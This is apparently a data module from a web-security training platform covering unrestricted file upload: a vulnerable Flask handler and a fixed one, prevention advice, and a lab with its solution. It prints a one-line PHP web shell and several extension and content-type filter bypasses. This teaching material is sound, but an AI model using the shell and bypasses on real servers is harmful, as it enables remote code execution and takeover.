import { VulnModule } from "../vulnerabilities";

export const fileUpload: VulnModule = {
  id: "file-upload",
  title: "Unrestricted File Upload",
  icon: "Upload",
  category: "Input Validation",
  severity: "Critical",
  owaspRef: "A04:2021 - Insecure Design",
  description:
    "File Upload vulnerabilities cho phép attacker upload file độc hại (web shell, malware) lên server. Nếu file được thực thi, attacker có thể chiếm quyền server.",
  howItWorks: `1. Ứng dụng cho phép upload file (avatar, document, etc.)
2. Không validate file type, content, hoặc extension
3. File được lưu ở location có thể truy cập web
4. Attacker upload web shell (file .php, .jsp, .py)
5. Truy cập web shell qua URL → Remote Code Execution`,
  impact: [
    "Remote Code Execution",
    "Web Shell → Full server control",
    "Malware distribution",
    "Defacement",
    "Denial of Service (upload file lớn)",
  ],
  prevention: [
    "Validate file type (content-based, not just extension)",
    "Rename uploaded files",
    "Store outside web root",
    "Scan with antivirus",
    "Set strict file size limits",
    "Disable execution permissions on upload directory",
  ],
  examples: [
    {
      title: "Avatar Upload",
      vulnerableCode: `@app.route('/upload', methods=['POST'])
def upload():
    file = request.files['avatar']
    # ❌ No validation - any file type accepted
    filename = file.filename
    file.save(os.path.join('static/uploads', filename))
    return f'Uploaded: /static/uploads/{filename}'`,
      secureCode: `import uuid
from werkzeug.utils import secure_filename

ALLOWED_EXTENSIONS = {'png', 'jpg', 'jpeg', 'gif'}
MAX_SIZE = 2 * 1024 * 1024  # 2MB

def allowed_file(filename):
    return '.' in filename and \\
           filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

@app.route('/upload', methods=['POST'])
def upload():
    file = request.files['avatar']
    
    # ✅ Validate extension
    if not allowed_file(file.filename):
        return 'Invalid file type', 400
    
    # ✅ Validate content type (magic bytes)
    header = file.read(4)
    file.seek(0)
    if header[:2] != b'\\xff\\xd8' and header[:4] != b'\\x89PNG':
        return 'Invalid file content', 400
    
    # ✅ Generate random filename
    ext = file.filename.rsplit('.', 1)[1].lower()
    filename = f"{uuid.uuid4().hex}.{ext}"
    
    # ✅ Save outside web root
    file.save(os.path.join('/var/uploads', filename))
    return f'Uploaded successfully'`,
      explanation:
        "Validate cả extension VÀ content (magic bytes). Rename file và lưu ngoài web root.",
      exploitExample: `# PHP Web Shell
<?php system($_GET['cmd']); ?>
# Save as shell.php, upload, access: /uploads/shell.php?cmd=whoami

# Bypass extension filter
shell.php.jpg
shell.php%00.jpg  (null byte)
shell.pHp  (case variation)
shell.php5
shell.phtml

# Bypass content-type
Content-Type: image/jpeg  (with PHP content)

# Double extension
shell.jpg.php

# .htaccess upload (Apache)
AddType application/x-httpd-php .jpg
# Then upload shell.jpg with PHP code`,
    },
  ],
  relatedTools: ["Burp Suite", "Weevely", "Metasploit"],
  labs: [
    {
      id: "upload-lab-1",
      title: "Upload Lab 1: Web Shell Upload",
      difficulty: "Intermediate",
      category: "File Upload",
      description: "Upload web shell lên server thông qua avatar upload form.",
      objective: "Có được Remote Code Execution thông qua file upload.",
      hints: [
        "Thử upload file .php thay vì ảnh",
        "Nếu bị chặn, thử bypass extension filter",
        "Tìm URL của uploaded file",
      ],
      solution: `1. Tạo web shell: <?php system($_GET['cmd']); ?>
2. Save as shell.php
3. Upload
4. Access: http://target.com/uploads/shell.php?cmd=id`,
      tools: ["Burp Suite", "Weevely"],
      steps: [
        "Upload ảnh bình thường, note upload path",
        "Tạo PHP web shell",
        "Upload web shell",
        "Nếu bị chặn, thử bypass techniques",
        "Access web shell URL",
        "Execute commands",
      ],
    },
  ],
  references: [
    {
      title: "OWASP File Upload",
      url: "https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload",
    },
    {
      title: "HackTricks - File Upload",
      url: "https://book.hacktricks.xyz/pentesting-web/file-upload",
    },
  ],
};
